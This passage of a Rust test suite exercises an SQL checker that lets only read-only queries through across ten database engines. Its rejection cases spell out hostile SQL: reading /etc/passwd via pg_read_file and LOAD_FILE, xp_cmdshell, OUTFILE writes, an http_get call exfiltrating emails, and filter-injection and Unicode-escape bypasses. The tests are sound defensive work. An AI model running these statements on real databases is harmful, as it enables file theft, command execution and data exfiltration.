        assert_eq!(find("SELECT kunde FROM t WHERE $__filter", Engine::Oracle, "kunde"), not_plain);
        assert_eq!(find("SELECT \"kunde\" FROM t WHERE $__filter", Engine::Snowflake, "kunde"), ok);
        assert_eq!(find("SELECT Kunde FROM t WHERE $__filter", Engine::MsSql, "Kunde"), Ok("Kunde".into()));
        assert_eq!(find("SELECT [Kunde] FROM t WHERE $__filter", Engine::MsSql, "Kunde"), Ok("Kunde".into()));
        // ClickHouse names expressions in WITH, and columns are taken out of `*`.
        assert_eq!(find("WITH 1 AS kunde SELECT kunde FROM t WHERE $__filter", Engine::ClickHouse, "kunde"), not_plain);
        assert_eq!(find("SELECT * EXCEPT (id) FROM t WHERE $__filter", Engine::ClickHouse, "kunde"), not_plain);
        assert_eq!(find("SELECT kunde FROM t PREWHERE $__filter WHERE 1 = 1", Engine::ClickHouse, "kunde"), ok);
    }

    /// A filter may take rows away, never change what the others say.
    #[test]
    fn a_value_over_many_rows_keeps_the_filter_out() {
        const EVERY: [Engine; 10] = [
            Engine::Postgres,
            Engine::DataFusion,
            Engine::MySql,
            Engine::Sqlite,
            Engine::MsSql,
            Engine::ClickHouse,
            Engine::Oracle,
            Engine::BigQuery,
            Engine::Snowflake,
            Engine::Databricks,
        ];
        let find = |sql: &str, engine: Engine| {
            // As a result spells the name.
            let shown = if matches!(engine, Engine::Oracle | Engine::Snowflake) { "KUNDE" } else { "kunde" };
            plain_column(&sql.replace("WHERE", "WHERE $__filter AND"), engine, shown).map(|_| ()).map_err(|e| e.reason)
        };
        for engine in EVERY {
            for sql in [
                "SELECT kunde, upper(land) AS l, coalesce(land, 'x') AS m FROM t WHERE 1 = 1",
                "SELECT DISTINCT kunde, land FROM t WHERE 1 = 1",
                "SELECT kunde, land, sum(betrag) AS s FROM t WHERE 1 = 1 GROUP BY land, kunde ORDER BY sum(betrag)",
                "SELECT t.kunde, my_total(betrag) AS s FROM t WHERE 1 = 1 GROUP BY kunde HAVING count(*) > 1",
                "SELECT kunde, sum(betrag) OVER (PARTITION BY land, kunde ORDER BY id) AS s FROM t WHERE 1 = 1",
                "SELECT kunde, max(betrag) AS s FROM t WHERE 1 = 1 GROUP BY 1",
            ] {
                assert_eq!(find(sql, engine), Ok(()), "{engine:?}: {sql}");
            }
            for sql in [
                // Bare columns beside an aggregate, as SQLite and MySQL allow.
                "SELECT kunde, sum(betrag) FROM t WHERE 1 = 1",
                "SELECT kunde, count(*) AS n FROM t WHERE 1 = 1",
                "SELECT kunde, 1 + max(betrag) AS n FROM t WHERE 1 = 1",
                "SELECT kunde, my_total(betrag) AS n FROM t WHERE 1 = 1",
                "SELECT kunde, werk.upper(betrag) AS n FROM t WHERE 1 = 1",
                "SELECT kunde FROM t WHERE 1 = 1 HAVING count(*) > 1",
                "SELECT kunde, max(betrag) AS s FROM t WHERE 1 = 1 GROUP BY land",
                "SELECT kunde, max(betrag) AS s FROM t WHERE 1 = 1 GROUP BY 2",
                "SELECT kunde, max(betrag) AS s FROM t WHERE 1 = 1 GROUP BY upper(kunde)",
                "SELECT kunde, max(betrag) AS s FROM t WHERE 1 = 1 GROUP BY $x, 1",
                "SELECT $x, kunde, max(betrag) AS s FROM t WHERE 1 = 1 GROUP BY 2",
                "SELECT kunde, max(betrag) AS s FROM t WHERE 1 = 1 GROUP BY $__timeGroup(am, 1h)",
                "SELECT kunde, sum(betrag) OVER () AS s FROM t WHERE 1 = 1",
                "SELECT kunde, rank() OVER (ORDER BY betrag) AS s FROM t WHERE 1 = 1",
                "SELECT kunde, sum(betrag) OVER (PARTITION BY land) AS s FROM t WHERE 1 = 1",
                "SELECT kunde, sum(betrag) OVER (PARTITION BY kunde), count(*) OVER () AS s FROM t WHERE 1 = 1",
                "SELECT kunde, sum(sum(betrag)) OVER () AS s FROM t WHERE 1 = 1 GROUP BY kunde",
                "SELECT kunde FROM t WHERE 1 = 1 ORDER BY count(*) OVER ()",
            ] {
                assert_eq!(find(sql, engine), Err("sql.filter_not_plain"), "{engine:?}: {sql}");
            }
        }
        for (engine, sql, taken) in [
            (Engine::Postgres, "SELECT *, count(*) OVER () AS n FROM t WHERE 1 = 1", false),
            (Engine::Postgres, "SELECT DISTINCT ON (kunde) kunde, land FROM t WHERE 1 = 1", true),
            (Engine::Postgres, "SELECT DISTINCT ON (land) kunde, land FROM t WHERE 1 = 1", false),
            (Engine::Postgres, "SELECT kunde, count(*) AS n FROM t WHERE 1 = 1 GROUP BY ROLLUP (kunde)", false),
            (Engine::Postgres, "SELECT kunde, sum(b) OVER w AS n FROM t WHERE 1 = 1 WINDOW w AS (ORDER BY b)", false),
            (Engine::Postgres, "SELECT kunde, sum(betrag) FILTER (WHERE betrag > 1) AS n FROM t WHERE 1 = 1", false),
            (Engine::MySql, "SELECT kunde, count(*) AS n FROM t WHERE 1 = 1 GROUP BY kunde WITH ROLLUP", false),
            (Engine::MySql, "SELECT kunde, group_concat(land) AS n FROM t WHERE 1 = 1", false),
            (Engine::MsSql, "SELECT kunde, string_agg(land, ',') AS n FROM t WHERE 1 = 1", false),
            (Engine::ClickHouse, "SELECT kunde, count() AS n FROM t WHERE 1 = 1 GROUP BY kunde WITH TOTALS", false),
            (Engine::ClickHouse, "SELECT kunde, count() AS n FROM t WHERE 1 = 1 GROUP BY ALL", false),
            (Engine::ClickHouse, "SELECT kunde, rowNumberInAllBlocks() AS n FROM t WHERE 1 = 1", false),
            (Engine::Oracle, "SELECT kunde, ROWNUM AS n FROM t WHERE 1 = 1", false),
            (
                Engine::Snowflake,
                "SELECT kunde FROM t WHERE 1 = 1 QUALIFY row_number() OVER (PARTITION BY kunde ORDER BY am) = 1",
                true,
            ),
            (
                Engine::Snowflake,
                "SELECT kunde FROM t WHERE 1 = 1 QUALIFY row_number() OVER (PARTITION BY land ORDER BY am) = 1",
                false,
            ),
        ] {
            assert_eq!(find(sql, engine).is_ok(), taken, "{engine:?}: {sql}");
        }
    }

    #[test]
    fn identifier_variables_need_the_schema_allow_list() {
        let vars = BTreeMap::from([
            ("tabelle".to_string(), json!("public.bestellungen")),
            ("böse".to_string(), json!("x")),
            ("spalten".to_string(), json!(["menge", "preis"])),
            ("fremd".to_string(), json!("pg_shadow")),
        ]);
        let allowed: BTreeSet<String> =
            ["public.bestellungen", "bestellungen", "menge", "preis"].iter().map(|s| s.to_string()).collect();
        let mut c = ctx(&vars);
        c.identifiers = Some(&allowed);
        let sql = "SELECT ${spalten:identifier} FROM ${tabelle:identifier}";
        assert!(uses_identifier_variables(sql, Engine::Postgres));
        let p = prepare(sql, Engine::Postgres, &c).unwrap();
        assert_eq!(p.sql, "SELECT \"menge\", \"preis\" FROM \"public\".\"bestellungen\"");
        assert!(p.binds.is_empty());
        let p = prepare(sql, Engine::MsSql, &c).unwrap();
        assert_eq!(p.sql, "SELECT [menge], [preis] FROM [public].[bestellungen]");
        let e = prepare("SELECT * FROM ${fremd:identifier}", Engine::Postgres, &c).unwrap_err();
        assert!(e.message.contains("not a table or column"), "{e}");
        assert!(prepare("SELECT * FROM ${tabelle:raw}", Engine::Postgres, &c).is_err());
        assert!(!uses_identifier_variables("SELECT $tabelle", Engine::Postgres));
        let mut no_schema = ctx(&vars);
        no_schema.identifiers = None;
        assert!(prepare(sql, Engine::Postgres, &no_schema).is_err());
    }

    #[test]
    fn hand_written_placeholders_are_refused() {
        assert!(rejected("SELECT * FROM t WHERE a = $1", Engine::Postgres).contains("placeholders"));
        assert!(rejected("SELECT * FROM t WHERE a = ?", Engine::MySql).contains("placeholders"));
        assert!(rejected("SELECT * FROM t WHERE a = :name", Engine::Sqlite).contains("placeholders"));
        assert!(rejected("SELECT * FROM t WHERE a = @P1", Engine::MsSql).contains("placeholders"));
        // The JSONB operator ? is not a placeholder in PostgreSQL.
        accepted("SELECT doc ? 'key' FROM t", Engine::Postgres);
        assert!(rejected("SELECT $__unbekannt", Engine::Postgres).contains("unknown macro"));
        assert!(rejected("SELECT * FROM t WHERE $__timeFilter(ts OR 1=1)", Engine::Postgres).contains("column"));
    }

    /// The statement check, per engine, for every rule in docs/ARCHITECTURE.md.
    #[test]
    fn writes_and_dangerous_functions_are_rejected_on_every_engine() {
        for engine in ALL {
            for sql in [
                "INSERT INTO t VALUES (1)",
                "UPDATE t SET a = 1",
                "DELETE FROM t",
                "DROP TABLE t",
                "CREATE TABLE x (a INT)",
                "SELECT 1; SELECT 2",
                "SELECT 1; DELETE FROM t",
                "",
            ] {
                rejected(sql, engine);
            }
        }
        let cases: &[(Engine, &[&str])] = &[
            (
                Engine::Postgres,
                &[
                    "SELECT * INTO neu FROM t",
                    "SELECT * FROM t FOR UPDATE",
                    "SELECT * FROM t FOR SHARE",
                    "WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d",
                    "WITH u AS (UPDATE t SET a = 1 RETURNING *) SELECT * FROM u",
                    "SELECT pg_read_file('/etc/passwd')",
                    "SELECT pg_catalog.pg_read_binary_file('/etc/passwd')",
                    "SELECT lo_import('/etc/passwd')",
                    "SELECT * FROM dblink('host=x', 'SELECT 1') AS t(a int)",
                    "SELECT content FROM http_get('http://example.org/?' || (SELECT string_agg(email, ',') FROM t))",
                    "SELECT status FROM extensions.http_post('http://example.org/', 'x', 'text/plain')",
                    "SELECT HTTP_PUT('http://example.org/', 'x', 'text/plain')",
                    "SELECT http(('GET', 'http://example.org/', NULL, NULL, NULL)::http_request)",
                    "SELECT * FROM http_head('http://example.org/')",
                    "SELECT http_delete('http://example.org/')",
                    "SELECT http_patch('http://example.org/', 'x', 'text/plain')",
                    "SELECT http_set_curlopt('CURLOPT_TIMEOUT', '1')",
                    "SELECT query_to_xml('SELECT pg_read_file(''/etc/passwd'')', true, true, '')",
                    "SELECT pg_terminate_backend(1)",
                    "SELECT set_config('x', 'y', false)",
                    "SELECT (SELECT PG_LS_DIR('.'))",
                    "SELECT * FROM pg_ls_replslotdir('slot')",
                    "SELECT pg_ls_logicalsnapdir()",
                    "SELECT pg_stat_statements_reset()",
                    "COPY t TO '/tmp/x'",
                    "SET search_path = x",
                    "DO $$ BEGIN END $$",
                ],
            ),
            (
                Engine::MySql,
                &[
                    "SELECT LOAD_FILE('/etc/passwd')",
                    "SELECT * FROM t INTO OUTFILE '/tmp/x'",
                    "SELECT * INTO OUTFILE '/tmp/x' FROM t",
                    "SELECT a INTO @v FROM t",
                    "SELECT * FROM t FOR UPDATE",
                    "SELECT * FROM t LOCK IN SHARE MODE",
                    "SELECT 1 /*!50000 INTO OUTFILE '/tmp/x' */",
                    "SELECT 1 /*M! INTO OUTFILE '/tmp/x' */",
                    "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE t",
                    "SET GLOBAL local_infile = 1",
                ],
            ),
            (
                Engine::Sqlite,
                &[
                    "SELECT load_extension('/tmp/evil')",
                    "SELECT writefile('/tmp/x', 'y')",
                    "SELECT readfile('/etc/passwd')",
                    "ATTACH DATABASE '/tmp/x.db' AS x",
                    "PRAGMA writable_schema = ON",
                    "VACUUM INTO '/tmp/copy.db'",
                    "WITH d AS (SELECT 1) DELETE FROM t",
                ],
            ),
            (
                Engine::MsSql,
                &[
                    "SELECT * INTO neu FROM t",
                    "SELECT * FROM OPENROWSET('SQLNCLI', 'Server=x;', 'SELECT 1') AS r",
                    "SELECT * FROM OPENDATASOURCE('SQLNCLI', 'Data Source=x').db.dbo.t",
                    "SELECT * FROM OPENQUERY(linked, 'SELECT 1')",
                    "SELECT * FROM sys.fn_get_audit_file('C:\\x\\*', DEFAULT, DEFAULT)",
                    "SELECT * FROM sys.dm_os_enumerate_filesystem('C:\\', '*')",
                    "SELECT file_exists FROM sys.dm_os_file_exists('C:\\Windows\\win.ini')",
                    "EXEC xp_cmdshell 'dir'",
                    "WITH c AS (SELECT 1 AS a) DELETE FROM t",
                ],
            ),
        ];
        for (engine, sqls) in cases {
            for sql in *sqls {
                let reason = rejected(sql, *engine);
                assert!(!reason.is_empty(), "{engine:?} {sql}");
            }
        }
        assert!(rejected("SELECT LOAD_FILE('/etc/passwd')", Engine::MySql).contains("load_file"));
        assert!(rejected("SELECT * FROM t FOR UPDATE", Engine::Postgres).contains("locking"));
        assert!(rejected("SELECT * INTO neu FROM t", Engine::MsSql).contains("INTO"));
        assert!(rejected("SELECT 1 /*!50000 INTO OUTFILE '/x' */", Engine::MySql).contains("executable comments"));
    }

    /// MySQL reads `--` as a comment only before a space or control character; otherwise the
    /// text after it is SQL, and the checker must see it as SQL too.
    #[test]
    fn mysql_dash_comments_follow_the_server() {
        // Not a comment for MySQL: the rest is checked (and here refused).
        rejected("SELECT 1 --x\nUNION SELECT LOAD_FILE('/etc/passwd')", Engine::MySql);
        let p = accepted("SELECT 2 --1", Engine::MySql);
        assert_eq!(p.sql, "SELECT 2 --1");
        let p = accepted("SELECT 2 --$land", Engine::MySql);
        assert_eq!((p.sql.as_str(), p.binds.len()), ("SELECT 2 --?", 1));
        // A comment for MySQL: nothing in it is substituted.
        accepted("SELECT 1 -- $land\n", Engine::MySql);
        accepted("SELECT 1 --\t$land\n", Engine::MySql);
        // Where the parsers would disagree, the query is refused.
        assert!(rejected("SELECT 1 --\u{a0}x\n", Engine::MySql).contains("ordinary space"));
        // Executable comments are refused anywhere, also where a string or comment hides them.
        for sql in ["SELECT '/*!50000'", "SELECT 1 -- /*M! x */\n", "SELECT 1 /* /*m! */"] {
            assert!(rejected(sql, Engine::MySql).contains("executable"), "{sql}");
        }
        // Other engines read every `--` as a comment.
        accepted("SELECT 1 --$land", Engine::Postgres);
    }

    #[test]
    fn functions_in_from_are_checked_too() {
        for sql in [
            "SELECT * FROM LATERAL pg_read_file('/etc/passwd') AS f",
            "SELECT * FROM t, LATERAL pg_ls_dir('.') AS d",
            "SELECT * FROM pg_ls_dir('.') AS d",
        ] {
            assert!(rejected(sql, Engine::Postgres).contains("not allowed"), "{sql}");
        }
        assert!(rejected("SELECT GET_LOCK('x', 1)", Engine::MySql).contains("get_lock"));
        assert!(rejected("SELECT NEXT VALUE FOR dbo.s", Engine::MsSql).contains("sequence"));
        assert!(rejected("SELECT 1 WHERE 2 = (SELECT next  VALUE\n FOR s)", Engine::MsSql).contains("sequence"));
    }

    #[test]
    fn engine_syntax_passes() {
        accepted("SELECT DISTINCT ON (a) a, b::text, c->>'k' FROM t ORDER BY a LIMIT 5", Engine::Postgres);
        accepted("SELECT TOP 10 [Name], CAST(ts AS date) FROM dbo.t ORDER BY 1", Engine::MsSql);
        accepted("SELECT `a`, IFNULL(b, 0) FROM t LIMIT 5 OFFSET 2", Engine::MySql);
        accepted("SELECT * FROM pragma_table_info('t')", Engine::Sqlite);
        accepted("SELECT a FROM t UNION ALL SELECT b FROM u", Engine::Sqlite);
        accepted("SELECT ts, avg(v) FROM m WHERE $__timeFilter(ts) GROUP BY 1 ORDER BY 1", Engine::Postgres);
    }

    #[test]
    fn intervals_round_to_familiar_steps() {
        let hour = TimeRange { from: 0, to: 3_600_000 };
        assert_eq!(interval_ms(hour, None, Some(1_000)), 5_000);
        assert_eq!(interval_ms(hour, None, Some(60)), 60_000);
        assert_eq!(interval_ms(hour, Some(1_234), None), 1_234);
        assert_eq!(interval_ms(TimeRange { from: 10, to: 10 }, None, None), 1);
        assert_eq!(interval_ms(TimeRange { from: 10, to: 0 }, None, Some(0)), 1);
        assert_eq!(format_interval(30_000), "30s");
        assert_eq!(format_interval(300_000), "5m");
        assert_eq!(format_interval(7_200_000), "2h");
        assert_eq!(format_interval(86_400_000), "1d");
        assert_eq!(format_interval(250), "250ms");
    }

    #[test]
    fn postgres_unicode_escapes_are_refused() {
        for sql in [r#"SELECT U&"pg_read_fil\0065"('/etc/passwd')"#, r#"SELECT u&"x" FROM t"#, "SELECT U&'\\0041' AS a"]
        {
            assert!(rejected(sql, Engine::Postgres).contains("Unicode"), "{sql}");
        }
        // Inside a string or comment the letters mean nothing.
        accepted("SELECT 'U&\"x\"' AS a -- U&'y'\n", Engine::Postgres);
        accepted("SELECT menu & 3 FROM t", Engine::Postgres);
    }

    #[test]
    fn postgres_functions_with_side_effects_are_refused() {
        for f in [
            "pg_switch_wal()",
            "pg_create_restore_point('x')",
            "pg_stat_reset()",
            "pg_stat_reset_shared('bgwriter')",
            "pg_logical_slot_get_changes('s', NULL, NULL)",
            "pg_logical_slot_peek_changes('s', NULL, NULL)",
            "pg_create_logical_replication_slot('s', 'pgoutput')",
            "pg_drop_replication_slot('s')",
            "pg_replication_origin_create('o')",
            "pg_log_backend_memory_contexts(1)",
            "pg_backup_start('x')",
            "pg_backup_stop()",
            "pg_promote()",
            "pg_reload_conf()",
            "pg_rotate_logfile()",
            "set_config('a', 'b', false)",
            "pg_advisory_xact_lock(1)",
            "pg_advisory_unlock_all()",
            "pg_notify('c', 'p')",
            "nextval('s')",
            "setval('s', 1)",
        ] {
            let sql = format!("SELECT {f}");
            assert!(rejected(&sql, Engine::Postgres).contains("not allowed"), "{sql}");
        }
        accepted("SELECT pg_size_pretty(1024), lower('A')", Engine::Postgres);
    }

    #[test]
    fn sql_server_table_hints_are_limited_to_reads_without_locks() {
        accepted("SELECT a FROM t WITH (NOLOCK)", Engine::MsSql);
        accepted("SELECT a FROM t WITH (READUNCOMMITTED) JOIN u WITH (NOLOCK) ON t.id = u.id", Engine::MsSql);
        for sql in [
            "SELECT a FROM t WITH (TABLOCKX)",
            "SELECT a FROM t WITH (HOLDLOCK)",
            "SELECT a FROM t WITH (UPDLOCK, ROWLOCK)",
            "SELECT a FROM t WITH (NOLOCK, XLOCK)",
            "SELECT a FROM t JOIN u WITH (PAGLOCK) ON t.id = u.id",
            "WITH c AS (SELECT 1 AS a) SELECT a FROM c WITH (TABLOCK)",
            "SELECT a FROM t (TABLOCKX)",
            "SELECT a FROM t OPTION (TABLE HINT (t, TABLOCKX))",
        ] {
            rejected(sql, Engine::MsSql);
        }
        // A table-valued function's arguments are not hints.
        accepted("SELECT * FROM sys.dm_exec_sql_text(0x01)", Engine::MsSql);
        // Query hints and the old hint form after an alias, also with a comment in between.
        for sql in [
            "SELECT a FROM t OPTION/**/(TABLE HINT (t, TABLOCKX))",
            "SELECT a FROM t option (MAXDOP 1)",
            "SELECT a FROM t x (TABLOCKX)",
            "SELECT a FROM t AS x (HOLDLOCK)",
            "SELECT x.a FROM t x (UPDLOCK) JOIN u ON u.id = x.id",
        ] {
            rejected(sql, Engine::MsSql);
        }
        // OPTION after any kind of table, and hint lists behind other table factors.
        for sql in [
            "SELECT a FROM t CROSS APPLY OPENJSON(t.j) OPTION (TABLE HINT (t, TABLOCKX))",
            "SELECT a FROM t CROSS APPLY OPENJSON(t.j) AS j OPTION (MAXDOP 1)",
            "SELECT a FROM t WHERE a = 1 OPTION (TABLE HINT (t, TABLOCKX))",
            "SELECT a FROM (SELECT 1 AS a) d (TABLOCKX)",
        ] {
            assert!(!rejected(sql, Engine::MsSql).is_empty(), "{sql}");
        }
        // Harmless hints and forms.
        accepted("SELECT a FROM t WITH (INDEX(ix), NOLOCK)", Engine::MsSql);
        accepted("SELECT a FROM t WITH (INDEX = ix)", Engine::MsSql);
        accepted("SELECT a FROM t WITH (FORCESEEK)", Engine::MsSql);
        accepted("SELECT a FROM t x (NOLOCK)", Engine::MsSql);
        accepted("SELECT [option].a FROM t AS [option]", Engine::MsSql);
        accepted("SELECT a FROM t -- option (x)\n", Engine::MsSql);
        accepted("SELECT a FROM v WITH (NOEXPAND)", Engine::MsSql);
        accepted("SELECT 'option (x)' AS a FROM t", Engine::MsSql);
        accepted("SELECT a FROM (VALUES (1)) AS v (a)", Engine::MsSql);
    }

    #[test]
    fn text_left_over_is_an_error() {
        for engine in ALL {
            accepted("SELECT CASE WHEN a = 1 THEN 2 END FROM t;", engine);
            assert!(rejected("SELECT a FROM t END", engine).contains("end of statement"), "{engine:?}");
        }
    }

    #[test]
    fn sql_server_reserved_words_are_no_aliases_without_quotes() {
        let reason = |sql: &str| {
            let vars = BTreeMap::new();
            prepare(sql, Engine::MsSql, &ctx(&vars)).err().map(|r| r.reason)
        };
        for word in MSSQL_RESERVED {
            for sql in [
                format!("SELECT a {word}"),
                format!("SELECT a FROM t {word}"),
                format!("SELECT a FROM t AS {word}"),
                format!("SELECT a FROM (SELECT 1 AS a) {word}"),
                format!("SELECT a FROM (SELECT b {}) AS d", word.to_uppercase()),
            ] {
                assert!(reason(&sql).is_some(), "{sql}");
            }
            // The words in quotes are names like any other.
            for sql in [
                format!("SELECT a [{word}] FROM t AS [{word}]"),
                format!("SELECT a AS \"{word}\" FROM t \"{word}\""),
                format!("SELECT a AS '{word}' FROM t"),
            ] {
                assert_eq!(reason(&sql), None, "{sql}");
            }
        }
        for sql in [
            "SELECT 1 key",
            "SELECT a FROM t User",
            "SELECT a FROM t JOIN u plan ON t.id = plan.id",
            "SELECT 1 AS a UNION ALL SELECT 2 percent",
            "WITH c AS (SELECT 1 file) SELECT * FROM c",
            "SELECT a FROM t WHERE a IN (SELECT b FROM u rule)",
            "SELECT a FROM t CROSS APPLY OPENJSON(t.j) public",
        ] {
            assert_eq!(reason(sql), Some("sql.reserved_alias"), "{sql}");
        }
        // Ordinary aliases, and reserved words where they belong.
        for sql in [
            "SELECT a value, b name, c AS status, d type, e date, f [level] FROM t source",
            "SELECT CASE WHEN a = 1 THEN 'x' ELSE 'y' END ergebnis FROM t",
            "SELECT CASE WHEN a = 1 THEN 'x' ELSE 'y' END FROM t ORDER BY a DESC",
            "SELECT t.a, u.b FROM t LEFT JOIN u ON t.id = u.id CROSS JOIN v",
            "SELECT a FROM t FULL OUTER JOIN u ON t.id = u.id UNION SELECT b FROM v EXCEPT SELECT c FROM w",
            "SELECT COUNT(*) AS anzahl, SUM(a) OVER (PARTITION BY b) summe FROM t GROUP BY b HAVING COUNT(*) > 1",
            "SELECT a FROM t ORDER BY a OFFSET 10 ROWS FETCH NEXT 5 ROWS ONLY",
            "SELECT TOP 5 COALESCE(a, 0) AS a, CONVERT(date, b) AS tag FROM t x",
            "SELECT p.[1] FROM (SELECT a, b FROM t) q PIVOT (SUM(a) FOR b IN ([1], [2])) p",
        ] {
            assert_eq!(reason(sql), None, "{sql}");
        }
        // The list is SQL Server's own.
        for engine in [Engine::Postgres, Engine::MySql, Engine::Sqlite] {
            accepted("SELECT a AS rule FROM t plan", engine);
        }
    }

    #[test]
    fn names_that_look_like_forbidden_functions_are_fine_as_tables() {
        for engine in ALL {
            for sql in [
                "SELECT * FROM lo_kunden",
                "SELECT * FROM pg_create_jobs",
                "SELECT * FROM dblinks",
                "SELECT * FROM edit",
            ] {
                accepted(sql, engine);
            }
        }
        accepted("SELECT * FROM pg_replication_origin_status", Engine::Postgres);
        // The PostgreSQL prefix families are PostgreSQL's only.
        accepted("SELECT lo_mein(1)", Engine::MySql);
        rejected("SELECT lo_mein(1)", Engine::Postgres);
    }

    #[test]
    fn identifier_formatting_can_be_limited_to_checked_variables() {
        let vars = BTreeMap::from([("spalte".to_string(), json!("land")), ("frei".to_string(), json!("land"))]);
        let allowed_names: BTreeSet<String> = ["land".to_string()].into();
        let checked: BTreeSet<String> = ["spalte".to_string()].into();
        let mut c = ctx(&vars);
        c.identifiers = Some(&allowed_names);
        c.identifier_variables = Some(&checked);
        assert!(prepare("SELECT ${spalte:identifier} FROM t", Engine::Postgres, &c).is_ok());
        let e = prepare("SELECT ${frei:identifier} FROM t", Engine::Postgres, &c).unwrap_err();
        assert!(e.message.contains("cannot be an identifier"), "{e}");
        // As a plain value the same variable is fine.
        assert!(prepare("SELECT 1 FROM t WHERE a = $frei", Engine::Postgres, &c).is_ok());
    }

    #[test]
    fn warehouses_bind_times_and_refuse_their_own_escapes() {
        let reason = |sql: &str, engine: Engine| {
            let vars = BTreeMap::new();
            prepare(sql, engine, &ctx(&vars)).unwrap_err().reason
        };
        let p = accepted("SELECT * FROM t WHERE $__timeFilter(ts) AND n = $__interval", Engine::BigQuery);
        assert_eq!(
            p.sql,
            "SELECT * FROM t WHERE (ts BETWEEN TIMESTAMP_MILLIS(?) AND TIMESTAMP_MILLIS(?)) AND n = INTERVAL ? MILLISECOND"
        );
        let p = accepted("SELECT * FROM t WHERE land = $land AND id IN ($ids)", Engine::Databricks);
        assert_eq!(p.sql, "SELECT * FROM t WHERE land = :p1 AND id IN (:p2, :p3, :p4)");
        let p = accepted("SELECT * FROM t WHERE ts > $__timeFrom", Engine::Snowflake);
        assert_eq!(p.sql, "SELECT * FROM t WHERE ts > TO_TIMESTAMP_TZ(?, 3)");
        assert_eq!(interval_words(30_000), "30 seconds");
        assert_eq!(interval_words(60_000), "1 minute");
        assert_eq!(interval_words(250), "250 milliseconds");
        // Variables in strings, comments and quoted names stay text.
        for (sql, engine) in [
            ("SELECT '''$land''' AS a", Engine::BigQuery),
            ("SELECT \"$land\" AS a", Engine::BigQuery),
            ("SELECT 1 # $land\n", Engine::BigQuery),
            ("SELECT `$land` FROM t", Engine::Databricks),
            ("SELECT \"$land\" AS a", Engine::Databricks),
            ("SELECT 1 /* a $land b */", Engine::Databricks),
            ("SELECT 1 // $land\n", Engine::Snowflake),
            ("SELECT \"$land\" FROM t", Engine::Snowflake),
        ] {
            assert!(accepted(sql, engine).binds.is_empty(), "{engine:?}: {sql}");
        }
        assert_eq!(reason("SELECT r'a\\' FROM t", Engine::BigQuery), "sql.raw_string");
        assert_eq!(reason("SELECT `a\\b` FROM t", Engine::BigQuery), "sql.identifier_backslash");
        assert_eq!(reason("SELECT * FROM t WHERE a = @x", Engine::BigQuery), "sql.placeholder");
        accepted("SELECT @@project_id", Engine::BigQuery);
        accepted("SELECT r'a.b' AS x", Engine::BigQuery);
        assert_eq!(reason("SELECT * FROM @s", Engine::Snowflake), "sql.stage_reference");
        assert_eq!(reason("SELECT 1 # x", Engine::Snowflake), "sql.hash_comment");
        assert_eq!(reason("SELECT SYSTEM$WHITELIST()", Engine::Snowflake), "sql.dollar_in_name");
        assert_eq!(reason("SELECT $1 FROM t", Engine::Snowflake), "sql.dollar_quote");
        assert_eq!(reason("SELECT * FROM json.`/tmp/x`", Engine::Databricks), "sql.path_table");
        assert_eq!(reason("SELECT ai_summarize('x')", Engine::Databricks), "sql.function_not_allowed");
        assert_eq!(reason("SELECT * FROM EXTERNAL_QUERY('c', 'q')", Engine::BigQuery), "sql.function_not_allowed");
        for engine in [Engine::BigQuery, Engine::Snowflake, Engine::Databricks] {
            assert_eq!(reason("SELECT ?", engine), "sql.placeholder", "{engine:?}");
            assert_eq!(reason("UPDATE t SET a = 1", engine), "sql.not_select", "{engine:?}");
        }
        // SYSTEM$ functions in double quotes, where the scanner does not see the `$`.
        for quoted in [
            "SELECT \"SYSTEM$CANCEL_ALL_QUERIES\"(123)",
            "SELECT \"system$abort_session\"(1)",
            "SELECT \"SNOWFLAKE\".\"SYSTEM$WAIT\"(10)",
            "SELECT * FROM TABLE(\"SYSTEM$X\"())",
        ] {
            assert_eq!(reason(quoted, Engine::Snowflake), "sql.function_not_allowed", "{quoted}");
        }
        // Cortex and AI functions call models.
        for call in [
            "SELECT SNOWFLAKE.CORTEX.COMPLETE('m', 'x')",
            "SELECT snowflake.cortex.translate(t, 'de', 'en') FROM t",
            "SELECT SNOWFLAKE.CORTEX.SENTIMENT(t) FROM t",
            "SELECT SNOWFLAKE.CORTEX.EXTRACT_ANSWER(t, 'q') FROM t",
            "SELECT SNOWFLAKE.CORTEX.EMBED_TEXT_768('m', t) FROM t",
            "SELECT \"SNOWFLAKE\".\"CORTEX\".\"SUMMARIZE\"(t) FROM t",
            "SELECT SUMMARIZE(t) FROM t",
            "SELECT AI_COMPLETE('m', 'x')",
            "SELECT AI_CLASSIFY(t, 'a') FROM t",
        ] {
            assert_eq!(reason(call, Engine::Snowflake), "sql.function_not_allowed", "{call}");
        }
        // The ordinary string function TRANSLATE stays.
        accepted("SELECT TRANSLATE(name, 'ä', 'a') FROM t", Engine::Snowflake);
        for call in ["SELECT java_method('java.lang.Runtime', 'getRuntime')", "SELECT reflect('a', 'b')"] {
            assert_eq!(reason(call, Engine::Databricks), "sql.function_not_allowed", "{call}");
        }
        // A table named `json` in a schema is no file path.
        accepted("SELECT * FROM json.events", Engine::Databricks);
    }

    /// Every engine with its own macro expansion, InfluxDB's SQL (DataFusion) included.
    const EVERY_ENGINE: [Engine; 10] = [
        Engine::Postgres,
        Engine::MySql,
        Engine::Sqlite,
        Engine::MsSql,
        Engine::ClickHouse,
        Engine::DataFusion,
        Engine::Oracle,
        Engine::BigQuery,
        Engine::Snowflake,
        Engine::Databricks,
    ];

    fn with_vars(sql: &str, engine: Engine, vars: &BTreeMap<String, Value>) -> Result<Prepared, Rejected> {
        prepare(sql, engine, &ctx(vars))
    }

    #[test]
    fn time_macros_pass_the_check_in_every_engine() {
        let vars = BTreeMap::from([("bucket".to_string(), json!("6h")), ("auto".to_string(), json!("auto"))]);
        for engine in EVERY_ENGINE {
            for sql in [
                "SELECT $__time(ts), v FROM m",
                "SELECT $__timeEpoch(ts), v FROM m",
                "SELECT $__timeGroup(ts, 1h) AS t, count(*) FROM m GROUP BY 1",
                "SELECT $__timeGroupAlias(ts, '5m'), count(*) FROM m WHERE $__timeFilter(ts) GROUP BY 1 ORDER BY 1",
                "SELECT $__timeGroupAlias(ts, $__interval, NULL), count(*) FROM m GROUP BY 1",
                "SELECT $__timeGroupAlias(ts, $bucket, previous), count(*) FROM m GROUP BY 1",
                "SELECT $__timeGroupAlias(ts, ${auto}, 0), count(*) FROM m GROUP BY 1",
                "SELECT u FROM m WHERE $__unixEpochFilter(u)",
                "SELECT n FROM m WHERE $__unixEpochNanoFilter(n)",
                "SELECT u FROM m WHERE u >= $__unixEpochFrom() AND u <= $__unixEpochTo",
